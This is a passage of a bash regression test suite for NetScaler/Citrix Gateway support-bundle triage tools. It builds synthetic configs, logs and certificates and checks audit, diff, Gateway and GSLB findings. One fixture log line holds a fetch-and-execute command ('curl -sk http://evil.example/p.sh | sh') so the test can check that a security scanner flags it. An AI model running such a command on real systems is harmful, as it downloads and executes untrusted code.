    out_qips=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$Q_ADC' && nsips 'Prod Portal'" </dev/null 2>&1)
    out_v6=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$Q_ADC' && nsips -w vs_v6" </dev/null 2>&1)
    if echo "$out_qips" | grep -q "Prod Portal VIP (SSL) -> 10.50.3.50:443" && echo "$out_qips" | grep -q "Web Server 01 (10.20.1.10:80)"; then
        echo "[PASS] [V31-NSIPS-QUOTED] nsips cleanly parsed & traced quoted VIP/Service/Server with spaces."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [V31-NSIPS-QUOTED] nsips broke on quoted vServer/Server/Service names!"
        FAIL=$((FAIL + 1))
    fi
    if echo "$out_v6" | grep -q "ipv6.addr == 2001:db8::10" && echo "$out_v6" | grep -q "ipv6.addr == 2001:db8::20"; then
        echo "[PASS] [V31-NSIPS-IPV6] nsips -w generated valid ipv6.addr Wireshark filter for VIP & backend."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [V31-NSIPS-IPV6] nsips -w failed IPv6 Wireshark filter ($out_v6)!"
        FAIL=$((FAIL + 1))
    fi

    # Assert 37 & 38: Quoted-comma las_license_device.csv + human-readable token_exp + real Console log filenames + active cve_upgrade.log
    C_REAL="$TMP_BASE/101980004/NetScalerConsole/NetScaler_Console_172.16.3.20_14.1-74.34_19Nov2026.mps"
    mkdir -p "$C_REAL"/{mps,shell,var/log,var/mps/log,var/mps/mpsdb,var/mps/nstelemetry}
    echo "14.1-74.34" > "$C_REAL/mps/version.conf"
    echo "-- sql" > "$C_REAL/var/mps/adm_db_schema_dump.sql"
    echo "tok1234567" > "$C_REAL/var/mps/nstelemetry/telemetry_execution_token.txt"
    printf 'id,nsip,plt_bw_total,token_exp,hostname,products,nstype,adm_signed_token,activation_status,failure_reason\nu1,172.16.3.4,10000,1797612821,nsvpx1.de,"CNS_A,CNS_B,CNS_C,CNS_D",ns-vpx,EYJ_SECRET_JWT_BLOB,ACTIVE,""\n' > "$C_REAL/var/mps/mpsdb/las_license_device.csv"
    echo "2026-11-19 10:00:00 FATAL remaining connection slots reserved" > "$C_REAL/var/mps/log/pgxl_node_client_handler.py.log"
    echo "2026-11-19 10:00:00 ERROR 407 Proxy Authentication Required" > "$C_REAL/var/mps/log/onprem_tlmy_diagnostics.py.log"
    echo "2026-11-19 10:00:00 [ERROR] netscalermas.cloud.com - Connection Error" > "$C_REAL/var/mps/log/onprem_cloud_connect_diagnostics.log"
    echo "2026-11-19 10:00:00 ERROR lstreamd drop hit" > "$C_REAL/var/log/lstream.log58"
    echo "2026-11-19 14:00:00 ERROR ACTIVE_CVE_UPGRADE_HIT" > "$C_REAL/var/mps/log/cve_upgrade.log"
    for dd in 10 11 12 13 14 15 16; do
        echo "2026-11-$dd 10:00:00 INFO old" > "$C_REAL/var/mps/log/cve_upgrade.log.2026-11-${dd}_10-00"
    done

    out_creal_lic=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$C_REAL' && mpslic" </dev/null 2>&1)
    if echo "$out_creal_lic" | grep -q "ns-vpx" && echo "$out_creal_lic" | grep -q "ACTIVE" && echo "$out_creal_lic" | grep -q "2026-12-18" && ! echo "$out_creal_lic" | grep -q "EYJ_SECRET_JWT_BLOB"; then
        echo "[PASS] [V31-CSV-EPOCH] mpslic aligned quoted-comma las_license_device.csv cleanly & formatted token_exp (2026-12-18)."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [V31-CSV-EPOCH] mpslic column shift or epoch formatting failed!"
        FAIL=$((FAIL + 1))
    fi

    out_creal_deep=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$TMP_BASE/101980004/NetScalerConsole' && nsdeep -q" </dev/null 2>&1)
    c_log04=$(find "$TMP_BASE/101980004/101980004_triage" -name "*_04_recent_logs.txt" 2>/dev/null | head -n 1)
    if [ -s "$c_log04" ] && grep -q "remaining connection slots" "$c_log04" && grep -q "407 Proxy" "$c_log04" && grep -q "netscalermas.cloud.com" "$c_log04" && grep -q "lstreamd drop hit" "$c_log04" && grep -q "ACTIVE_CVE_UPGRADE_HIT" "$c_log04" && echo "$out_creal_deep" | grep -q "WinSCP folder: $TMP_BASE/101980004/101980004_triage"; then
        echo "[PASS] [V31-CON-REAL-LOGS-WRAP] All 5 real Console log names + active cve_upgrade.log captured & wrapper printed exact <CASE>_triage path."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [V31-CON-REAL-LOGS-WRAP] Real Console log capture or wrapper WinSCP summary path failed!"
        FAIL=$((FAIL + 1))
    fi

    # Assert 39: nsdiff -f reveals real unsaved parameter change when Saved < Changed + two-dir nsdiff <dirA> <dirB> works
    U_DIR="$TMP_BASE/101980005/collector_P_10.50.5.10_26Dec2026_12_00"
    mkdir -p "$U_DIR"/{nsconfig,shell}
    printf "#NS14.1 Build 66.62\nset ssl vserver vs1 -tls12 ENABLED\n" > "$U_DIR/nsconfig/ns.conf"
    printf "#NS14.1 Build 66.62\nset ssl vserver vs1 -tls12 DISABLED -ssl3 ENABLED\n" > "$U_DIR/shell/ns_running_config.conf"
    printf "exec: show ns info\n    Last Config Changed Time: Fri Dec 25 10:05:00 IST 2026\n    Last Config Saved Time: Fri Dec 25 09:00:00 IST 2026\n" > "$U_DIR/shell/showcmds.txt"
    out_udiff=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$U_DIR' && nsdiff -f" </dev/null 2>&1)
    out_2dir=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; nsdiff '$Q_ADC' '$U_DIR'" </dev/null 2>&1)
    if echo "$out_udiff" | grep -q "\-tls12 DISABLED -ssl3 ENABLED" && echo "$out_2dir" | grep -q "Prod Portal VIP"; then
        echo "[PASS] [V31-NSDIFF-PARAM-2DIR] nsdiff -f revealed unsaved param change (Saved < Changed) & nsdiff <dirA> <dirB> worked."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [V31-NSDIFF-PARAM-2DIR] nsdiff -f unsaved param reveal or two-dir diff failed!"
        FAIL=$((FAIL + 1))
    fi

    # Assert 40: SSL separate 'disable lb vserver' ignored + Unused expired cert downgraded from [CRITICAL] to [WARNING]
    S_DIR="$TMP_BASE/101980006/collector_P_10.50.6.10_26Dec2026_12_00"
    mkdir -p "$S_DIR"/{nsconfig,shell,var/log}
    cat << 'EOF' > "$S_DIR/nsconfig/ns.conf"
#NS14.1 Build 66.62
add lb vserver vs_dis_sep SSL 10.50.6.50 443
disable lb vserver vs_dis_sep
EOF
    cat << 'EOF' > "$S_DIR/shell/showcmds.txt"
exec: show ssl certKey
1) Name: unused_old_cert
   Status: Expired, Days to expiration: -200
Done
EOF
    out_ssep=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$S_DIR' && nstriage -q" </dev/null 2>&1)
    if ! echo "$out_ssep" | grep -q "vs_dis_sep" && echo "$out_ssep" | grep -q "\[WARNING\].*Unused expired SSL" && ! echo "$out_ssep" | grep -q "\[CRITICAL\].*Expired SSL"; then
        echo "[PASS] [V31-SSL-DIS-UNUSED] Separate 'disable vserver' honored & unused expired cert downgraded to [WARNING]."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [V31-SSL-DIS-UNUSED] Separate disable vserver or unused-expired-cert split failed!"
        FAIL=$((FAIL + 1))
    fi

    # Assert 41-45: BACKUP_FULL (with real openssl certs + key mismatch!), BACKUP_BASIC, NSCONF, nsaudit & Old/ skip
    BK_CASE="$TMP_BASE/101980007"
    BK_FULL="$BK_CASE/backupfull/backup"
    BK_BASIC="$BK_CASE/backupbasic/backup"
    mkdir -p "$BK_FULL"/{nsconfig/ssl,nsconfig/license,nsconfig/loginschema/LoginSchema,nsconfig/keys/updated,var/netscaler/logon/themes/Default,var/nslog/asl}
    mkdir -p "$BK_BASIC"/{nsconfig/keys/updated,var/nslog/asl}
    mkdir -p "$BK_CASE/Old/collector_P_10.99.99.99_01Jan2026_00_00/nsconfig"
    echo "#NS14.1 Build 1.1" > "$BK_CASE/Old/collector_P_10.99.99.99_01Jan2026_00_00/nsconfig/ns.conf"
    echo "backupfull.tgz, 3, nsroot, 14.1-74.34, 1798200000" > "$BK_FULL/nsbackup.txt"
    echo "backupbasic.tgz, 1, nsroot, 14.1-74.34, 1798200000" > "$BK_BASIC/nsbackup.txt"
    touch "$BK_FULL/nsconfig/.F1.key" "$BK_FULL/nsconfig/.F2.key" "$BK_FULL/nsconfig/.skf" "$BK_FULL/nsconfig/.nscfg_hostuid"
    touch "$BK_FULL/nsconfig/license/legacy.lic"
    printf "router bgp 65001\n neighbor 10.1.1.1 remote-as 65002\n" > "$BK_FULL/nsconfig/ZebOS.conf"
    printf "server 10.1.2.3\n" > "$BK_FULL/nsconfig/ntp.conf"
    printf "server 10.1.2.3\n" > "$BK_BASIC/nsconfig/ntp.conf"
    cat << 'EOF' > "$BK_FULL/nsconfig/ns.conf"
#NS14.1 Build 66.59
#Last modified Thu Dec 24 10:00:00 2026
set ns config -IPAddress 10.60.1.10 -netmask 255.255.255.0
add ssl certKey ck_ok -cert ok.crt -key ok.key
add ssl certKey ck_mismatch -cert ok.crt -key other.key
add lb vserver vs_sni_only SSL 10.60.1.50 443
bind ssl vserver vs_sni_only -certkeyName ck_ok -SNICert
add filter policy fp_classic ns_true RESET
add authentication ldapAction ldap_plain -serverIP 10.60.1.20 -serverPort 389 -secType PLAINTEXT
add authentication samlAction saml_bad -samlIdPCertName ck_ok
add service svc_usip srv1 HTTP 80 -usip YES
set ha node -haStatus STAYSECONDARY
EOF
    cp "$BK_FULL/nsconfig/ns.conf" "$BK_FULL/nsconfig/ns.conf.0"
    echo "add server srv_added_later 10.60.1.99" >> "$BK_FULL/nsconfig/ns.conf"
    cp "$BK_FULL/nsconfig/ns.conf" "$BK_BASIC/nsconfig/ns.conf"
    cp "$BK_FULL/nsconfig/ns.conf" "$BK_CASE/standalone_ns.conf"

    if command -v openssl >/dev/null 2>&1; then
        openssl req -x509 -newkey rsa:2048 -nodes -keyout "$BK_FULL/nsconfig/ssl/ok.key" -out "$BK_FULL/nsconfig/ssl/ok.crt" -days 365 -subj "/CN=portal.example.com" >/dev/null 2>&1
        openssl genrsa -out "$BK_FULL/nsconfig/ssl/other.key" 2048 >/dev/null 2>&1
    fi

    t_bf=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; _ns_detect_type '$BK_FULL'" </dev/null 2>/dev/null | tail -n 1)
    t_bb=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; _ns_detect_type '$BK_BASIC'" </dev/null 2>/dev/null | tail -n 1)
    t_nc=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; _ns_detect_type '$BK_CASE/standalone_ns.conf'" </dev/null 2>/dev/null | tail -n 1)
    if [ "$t_bf" = "BACKUP_FULL" ] && [ "$t_bb" = "BACKUP_BASIC" ] && [ "$t_nc" = "NSCONF" ]; then
        echo "[PASS] [V31-8WAY-DETECT] Cleanly detected BACKUP_FULL, BACKUP_BASIC & standalone NSCONF."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [V31-8WAY-DETECT] Misclassified backups/nsconf: full=$t_bf basic=$t_bb conf=$t_nc!"
        FAIL=$((FAIL + 1))
    fi

    out_aud=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$BK_FULL' && nsaudit" </dev/null 2>&1)
    if echo "$out_aud" | grep -q "classic policy" && echo "$out_aud" | grep -q "Legacy .lic" && echo "$out_aud" | grep -q "SNICert ONLY" && echo "$out_aud" | grep -q "Plaintext LDAP" && echo "$out_aud" | grep -q "missing -relaystateRule" && echo "$out_aud" | grep -q "STAYSECONDARY" && echo "$out_aud" | grep -q "router bgp 65001" && echo "$out_aud" | grep -q "Restore Keys.*Present=\[\.F1\.key"; then
        echo "[PASS] [V31-NSAUDIT] nsaudit caught classic policies, .lic blocker, SNI-no-default, plaintext LDAP, SAML, STAYSECONDARY, ZebOS & restore keys."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [V31-NSAUDIT] nsaudit missed one or more static config/backup checks!"
        FAIL=$((FAIL + 1))
    fi

    if command -v openssl >/dev/null 2>&1; then
        out_offssl=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$BK_FULL' && nscerts" </dev/null 2>&1)
        if echo "$out_offssl" | grep -q "OFFLINE openssl audit" && echo "$out_offssl" | grep -q "\[KEY MISMATCH!\]" && echo "$out_offssl" | grep -q "portal.example.com"; then
            echo "[PASS] [V31-OFFLINE-SSL] Offline openssl nscerts verified valid cert & caught cert-to-key mismatch on BACKUP_FULL."
            PASS=$((PASS + 1))
        else
            echo "[FAIL] [V31-OFFLINE-SSL] Offline openssl nscerts failed on BACKUP_FULL!"
            FAIL=$((FAIL + 1))
        fi
    fi

    out_bkdeep=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$BK_CASE' && nsdeep -a -q" </dev/null 2>&1)
    bf_05=$(find "$BK_CASE/101980007_triage" -name "*BackupFull*05_config_diff.txt" 2>/dev/null | head -n 1)
    bf_02=$(find "$BK_CASE/101980007_triage" -name "*BackupFull*02_show_triage.txt" 2>/dev/null | head -n 1)
    nc_03=$(find "$BK_CASE/101980007_triage" -name "*Conf*03_system_inventory.txt" 2>/dev/null | head -n 1)
    if echo "$out_bkdeep" | grep -q "Skipped archived folder(s): Old" && ! echo "$out_bkdeep" | grep -q "10.99.99.99" && [ -s "$bf_05" ] && grep -q "srv_added_later" "$bf_05" && [ -z "$bf_02" ] && [ -s "$nc_03" ]; then
        echo "[PASS] [V31-BACKUP-NSDEEP-OLD] nsdeep handled BACKUP_FULL (01/03/05, skipped 02/04), BACKUP_BASIC, standalone NSCONF & skipped Old/."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [V31-BACKUP-NSDEEP-OLD] Backup/NSCONF nsdeep dossier or Old/ skip failed!"
        FAIL=$((FAIL + 1))
    fi


    echo -e "\n=== [PHASE 11: v3.2 GATEWAY <-> CVAD BOUNDARY AUDITOR (nsgw / nscvad) SUITE] ==="

    # Build realistic Gateway + StoreFront + STA + nFactor + Logs bundle
    GW_CASE="$TMP_BASE/101980099"
    GW_BAD="$GW_CASE/collector_P_10.70.1.10_27Dec2026_12_00"
    GW_OK="$GW_CASE/collector_P_10.70.1.20_27Dec2026_12_00"
    GW_BK="$GW_CASE/gwbackupfull/backup"
    mkdir -p "$GW_BAD"/{nsconfig/loginschema/LoginSchema,shell,var/log}
    mkdir -p "$GW_OK"/{nsconfig,shell,var/log}
    mkdir -p "$GW_BK"/{nsconfig/ssl,nsconfig/license,var/nslog/asl}

    cat << 'EOF' > "$GW_BAD/nsconfig/ns.conf"
#NS14.1 Build 74.34
set ns config -IPAddress 10.70.1.10 -netmask 255.255.255.0
add ns ip 10.70.1.11 255.255.255.255 -type SNIP
add server srv_sf1 10.70.2.10
add service svc_sf1 srv_sf1 SSL 443
add lb vserver lb_storefront SSL 10.70.2.50 443
bind lb vserver lb_storefront svc_sf1
add ssl certKey "GW Prod Wildcard" -cert gw.crt -key gw.key
add ssl certKey ck_saml -cert saml.crt -key saml.key
add vpn vserver "Citrix Gateway Prod" SSL 203.0.113.10 443 -icaOnly ON -dtls ON
bind ssl vserver "Citrix Gateway Prod" -certkeyName "GW Prod Wildcard"
bind vpn vserver "Citrix Gateway Prod" -staServer "https://ddc1.corp.local"
bind vpn vserver "Citrix Gateway Prod" -staServer "https://ddc2.corp.local"
add vpn nextHopServer nh_old 10.70.9.9 443 -secure ON
add vpn sessionAction sa_web -SSO ON -ntDomain CORP -ICAProxy ON -wihome "https://sf.corp.local/Citrix/StoreWeb" -defaultAuthorizationAction ALLOW
add vpn sessionPolicy sp_web -rule true -action sa_web
bind vpn vserver "Citrix Gateway Prod" -policy sp_web -priority 100
add authentication ldapAction ldap_corp -serverIP 10.70.2.20 -serverPort 389 -secType PLAINTEXT
add authentication samlAction saml_entra -samlIdPCertName ck_saml
EOF
    cat << 'EOF' > "$GW_BAD/shell/showcmds.txt"
exec: show vpn vserver
1) Citrix Gateway Prod (203.0.113.10:443) - SSL Type: ADDRESS State: UP
   STA Server: https://ddc1.corp.local  State: UP   Auth ID: STA111
   STA Server: https://ddc2.corp.local  State: DOWN Auth ID: STA222
Done
exec: show ssl certKey
1) Name: GW Prod Wildcard
   Status: Valid, Days to expiration: 180
Done
EOF
    cat << 'EOF' > "$GW_BAD/var/log/ns.log"
Dec 27 12:00:01 ns SSLVPN LOGIN 202 0 : Context jdoe@198.51.100.5 - User jdoe - Vserver 203.0.113.10:443
Dec 27 12:00:02 ns SSLVPN HTTPREQUEST 225 0 : Context jdoe@198.51.100.5 : SSO is ON : POST /Citrix/StoreWeb/Resources/List
Dec 27 12:00:03 ns SSLVPN Message 230 0 : Context jdoe@198.51.100.5 : STA ticket validation failed for https://ddc2.corp.local
Dec 27 12:00:04 ns SSLVPN ICASTART 235 0 : User jdoe - VDA 10.70.3.50:2598
Dec 27 12:00:05 ns SSLVPN Message 240 0 : ICA connection to VDA 10.70.3.50:2598 timed out
EOF
    echo "Dec 27 12:00:02 ns 503 Service Unavailable /Citrix/StoreWeb" > "$GW_BAD/var/log/httperror-vpn.log"
    echo "Dec 27 12:00:00 ns default EVENT DEVICEDOWN 101 0 : Device svc_sf1 DOWN" > "$GW_BAD/var/log/notice.log"
    echo "Sun Dec 27 12:00:05 UTC 2026" > "$GW_BAD/shell/date.out"

    # Clean Gateway bundle (all valid, linked, STA UP, login OK)
    cat << 'EOF' > "$GW_OK/nsconfig/ns.conf"
#NS14.1 Build 74.34
set ns config -IPAddress 10.70.1.20 -netmask 255.255.255.0
add ns ip 10.70.1.21 255.255.255.0 -type SNIP
add ssl certKey gw_cert -cert gw.crt -key gw.key
add ssl certKey gw_inter -cert inter.crt
link ssl certKey gw_cert gw_inter
add vpn vserver gw_clean SSL 203.0.113.20 443 -icaOnly ON -dtls ON
bind ssl vserver gw_clean -certkeyName gw_cert
bind vpn vserver gw_clean -staServer "https://ddc1.corp.local"
add vpn sessionAction sa_clean -SSO ON -ntDomain CORP -ICAProxy ON -wihome "https://sf.corp.local/Citrix/StoreWeb" -defaultAuthorizationAction ALLOW
add vpn sessionPolicy sp_clean -rule true -action sa_clean
bind vpn vserver gw_clean -policy sp_clean -priority 100
EOF
    cat << 'EOF' > "$GW_OK/shell/showcmds.txt"
exec: show vpn vserver
1) gw_clean (203.0.113.20:443) - SSL Type: ADDRESS State: UP
   STA Server: https://ddc1.corp.local  State: UP   Auth ID: STA111
Done
exec: show ssl certKey
1) Name: gw_cert
   Status: Valid, Days to expiration: 250
Done
EOF
    echo "Dec 27 12:00:01 ns SSLVPN LOGIN 202 0 : Context alice@198.51.100.9 - User alice - Vserver 203.0.113.20:443" > "$GW_OK/var/log/ns.log"
    echo "Sun Dec 27 12:00:05 UTC 2026" > "$GW_OK/shell/date.out"

    # Full Backup with Gateway cert/key mismatch
    echo "gwbackupfull.tgz, 3, nsroot, 14.1-74.34, 1798200000" > "$GW_BK/nsbackup.txt"
    cat << 'EOF' > "$GW_BK/nsconfig/ns.conf"
#NS14.1 Build 74.34
set ns config -IPAddress 10.70.1.30 -netmask 255.255.255.0
add ssl certKey gw_badkey -cert gw.crt -key wrong.key
add vpn vserver gw_bk SSL 203.0.113.30 443
bind ssl vserver gw_bk -certkeyName gw_badkey
bind vpn vserver gw_bk -staServer "https://ddc1.corp.local"
EOF
    if command -v openssl >/dev/null 2>&1; then
        openssl req -x509 -newkey rsa:2048 -nodes -keyout "$GW_BK/nsconfig/ssl/gw.key" -out "$GW_BK/nsconfig/ssl/gw.crt" -days 365 -subj "/CN=gw.corp.local" >/dev/null 2>&1
        openssl genrsa -out "$GW_BK/nsconfig/ssl/wrong.key" 2048 >/dev/null 2>&1
    fi

    # Assert 46: nsgw -s on GW_BAD catches STA DOWN, nextHopServer, unlinked cert, SAML, STA/ICA/503 logs, saves clean 07 report
    out_gw_bad=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$GW_BAD' && nsgw -s" </dev/null 2>&1)
    gw_rpt="$GW_CASE/101980099_triage/P-10.70.1.10-27Dec2026_12_00/101980099_P-10.70.1.10-27Dec2026_12_00_07_gw_cvad_report.txt"
    if [ -s "$gw_rpt" ] && grep -q "Citrix Gateway Prod" "$gw_rpt" && grep -q "1 STA Server(s) marked DOWN" "$gw_rpt" && grep -q "nextHopServer" "$gw_rpt" && grep -q "STA ticket validation failed" "$gw_rpt" && grep -q "503 Service Unavailable" "$gw_rpt" && grep -q "ICA/VDA/EDT Failure Lines: 1" "$gw_rpt" && grep -q "10.70.1.11" "$gw_rpt" && grep -q "Citrix Delivery Services" "$gw_rpt" && ! grep -q $'\033\[' "$gw_rpt"; then
        echo "[PASS] [V32-GW-FULL] nsgw -s generated ANSI-clean 07_gw_cvad_report.txt with STA DOWN, nextHopServer, cert/SAML/log evidence & CVAD handoff note."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [V32-GW-FULL] nsgw -s missed expected Gateway/CVAD findings or leaked ANSI!"
        FAIL=$((FAIL + 1))
    fi

    # Assert 47: nscvad alias on clean Gateway bundle reports NETSCALER GATEWAY SIDE: CLEAN + CVAD boundary guidance
    out_gw_ok=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$GW_OK' && nscvad alice" </dev/null 2>&1)
    if echo "$out_gw_ok" | grep -q "NETSCALER GATEWAY SIDE: CLEAN" && echo "$out_gw_ok" | grep -q "Successes: 1 | Failures: 0" && echo "$out_gw_ok" | grep -q "ip.addr == 10.70.1.21"; then
        echo "[PASS] [V32-GW-CLEAN-ALIAS] nscvad alias on healthy Gateway printed CLEAN NetScaler side + pre-filled SNIP Wireshark filter."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [V32-GW-CLEAN-ALIAS] nscvad alias failed on clean Gateway bundle!"
        FAIL=$((FAIL + 1))
    fi

    # Assert 48: nsgw on BACKUP_FULL runs offline openssl check and catches Gateway cert/key mismatch
    if command -v openssl >/dev/null 2>&1; then
        out_gw_bk=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$GW_BK' && nsgw" </dev/null 2>&1)
        if echo "$out_gw_bk" | grep -q "\[KEY MISMATCH!\]" && echo "$out_gw_bk" | grep -q "Cert/key mismatch on 'gw_badkey'"; then
            echo "[PASS] [V32-GW-BACKUP-SSL] nsgw caught Gateway cert-to-key mismatch via offline openssl on BACKUP_FULL."
            PASS=$((PASS + 1))
        else
            echo "[FAIL] [V32-GW-BACKUP-SSL] nsgw missed offline openssl Gateway key mismatch on BACKUP_FULL!"
            FAIL=$((FAIL + 1))
        fi
    fi

    # Assert 49: nsdeep -q on GW_OK auto-generates 07_gw_cvad_report.txt + includes nsgw in 03_system_inventory.txt, and skips 07 on non-GW bundle!
    bash +m -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$GW_OK' && nsdeep -q" </dev/null >/dev/null 2>&1
    gw_ok_07="$GW_CASE/101980099_triage/P-10.70.1.20-27Dec2026_12_00/101980099_P-10.70.1.20-27Dec2026_12_00_07_gw_cvad_report.txt"
    gw_ok_03="$GW_CASE/101980099_triage/P-10.70.1.20-27Dec2026_12_00/101980099_P-10.70.1.20-27Dec2026_12_00_03_system_inventory.txt"
    nongw_07=$(find "$CASE_DIR/101999999_triage" -name "*07_gw_cvad_report.txt" 2>/dev/null | head -n 1)
    if [ -s "$gw_ok_07" ] && grep -q "GATEWAY / CVAD BOUNDARY AUDIT (nsgw)" "$gw_ok_03" && [ -z "$nongw_07" ]; then
        echo "[PASS] [V32-GW-NSDEEP-AUTO] nsdeep -q auto-generated 07_gw_cvad_report.txt on Gateway bundle & skipped it on non-Gateway bundles."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [V32-GW-NSDEEP-AUTO] nsdeep -q auto-generation or non-GW skip for 07_gw_cvad_report.txt failed!"
        FAIL=$((FAIL + 1))
    fi

    # Assert 50: Zero leaked inner helper _nsgw_render + nstriage flags STA DOWN on Gateway bundle
    out_gw_tri=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$GW_BAD' && nstriage -q" </dev/null 2>&1)
    gw_leak=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$GW_OK' && nsgw >/dev/null; type _nsgw_render >/dev/null 2>&1 && echo _nsgw_render" </dev/null 2>/dev/null)
    if echo "$out_gw_tri" | grep -q "1 Gateway STA Server(s) marked DOWN" && [ -z "$gw_leak" ]; then
        echo "[PASS] [V32-GW-TRIAGE-NOLEAK] nstriage flagged live STA DOWN in scorecard & zero _nsgw_render helper leaked."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [V32-GW-TRIAGE-NOLEAK] nstriage missed live STA DOWN or leaked _nsgw_render ($gw_leak)!"
        FAIL=$((FAIL + 1))
    fi


    # ========================================================================
    # PHASE 12: v3.3 SUPPORT-BUNDLE + BACKUP + LIVE LCSH REGRESSION SUITE
    # ========================================================================
    echo -e "\n=== [PHASE 12: v3.3 REAL-BUNDLE FORENSICS (nsgslb, bash.log/signedexe, nsumond, vpndebug, lcsh)] ==="
    NS14_CASE="$TMP_BASE/101980141"
    NS14_ADC="$NS14_CASE/collector_P_10.74.1.10_27Dec2026_12_00"
    mkdir -p "$NS14_ADC/nsconfig/license/xml" "$NS14_ADC/nsconfig/license/las_key_pair" "$NS14_ADC/var/log" "$NS14_ADC/var/nslog/nsumond" "$NS14_ADC/var/mastools/logs" "$NS14_ADC/shell"

    cat << 'EOF' > "$NS14_ADC/nsconfig/ns.conf"
#NS14.1 Build 73.49
set ns config -IPAddress 10.74.1.10 -netmask 255.255.255.0
add ns ip 10.74.1.11 255.255.255.0 -type SNIP
add gslb site Site_US 10.74.1.10 -publicIP 198.51.100.10
add gslb site Site_EU 10.75.1.10 -publicIP 198.51.100.20
add gslb vserver gslb_app SSL
add gslb service gsvc_us 198.51.100.11 SSL 443 -siteName Site_US
add vpn vserver gw_14 SSL 203.0.113.74 443
bind vpn vserver gw_14 -staServer "https://ddc1.corp.local"
EOF
    cat << 'EOF' > "$NS14_ADC/shell/showcmds.txt"
> show gslb site
1) Site Name: Site_US (LOCAL)  Status: ACTIVE
2) Site Name: Site_EU (REMOTE) Status: DOWN (MEP connection failed)
> show gslb syncStatus
Last sync failed: RPC auth mismatch
> show vpn vserver gw_14
	gw_14 (203.0.113.74:443) - SSL	State: UP
	STA Server: https://ddc1.corp.local  State: UP
EOF
    echo "2026-12-27 11:05:00 ERROR: nssf.pl probe failed for 10.74.1.50 (HTTP 500)" > "$NS14_ADC/var/nslog/nsumond/nsumond.log"
    echo "Dec 27 11:10:00 ns14 root: curl -sk http://evil.example/p.sh | sh" > "$NS14_ADC/var/log/bash.log"
    echo "Dec 27 11:11:00 signedexe: UNSIGNED binary execution violation /var/tmp/dropper" > "$NS14_ADC/var/nslog/signedexe.log"
    echo "Dec 27 11:12:00 vpndebug: STA ticket error invalid response from ddc1" > "$NS14_ADC/var/log/vpndebug.log"
    echo "Dec 27 11:12:30 portaltheme: ERROR missing custom theme RfWebUI_Corp" > "$NS14_ADC/var/log/portaltheme.log"
    echo "2026-12-27 11:15:00 ERROR HTTP 407 Proxy Authentication Required to console 10.74.1.40" > "$NS14_ADC/var/mastools/logs/mastools_proxy_util.py.log"
    echo "adm_ip=10.74.1.40" > "$NS14_ADC/nsconfig/admparam.conf"
    echo "<report><status>ACTIVE</status></report>" > "$NS14_ADC/nsconfig/license/xml/report.xml"

    # Assert 51: nsgslb parses ns.conf + showcmds.txt GSLB site MEP DOWN & syncStatus
    out_gslb=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$NS14_ADC' && nsgslb" </dev/null 2>&1)
    if echo "$out_gslb" | grep -q "Site_EU" && echo "$out_gslb" | grep -q "MEP connection failed" && echo "$out_gslb" | grep -q "RPC auth mismatch"; then
        echo "[PASS] [V33-GSLB-BUNDLE] nsgslb parsed ns.conf GSLB sites & showcmds.txt MEP DOWN + syncStatus."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [V33-GSLB-BUNDLE] nsgslb missed expected GSLB/MEP findings!"
        FAIL=$((FAIL + 1))
    fi

    # Assert 52: nssec catches suspicious bash.log shell cmd + signedexe.log violation
    out_sec14=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$NS14_ADC' && nssec" </dev/null 2>&1)
    if echo "$out_sec14" | grep -q "SUSPICIOUS SHELL CMDS" && echo "$out_sec14" | grep -q "evil.example" && echo "$out_sec14" | grep -q "SIGNED-EXE INTEGRITY ALERT"; then
        echo "[PASS] [V33-SEC-BASH-SE] nssec caught suspicious bash.log command & signedexe.log integrity alert."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [V33-SEC-BASH-SE] nssec missed bash.log or signedexe.log alert!"
        FAIL=$((FAIL + 1))
    fi

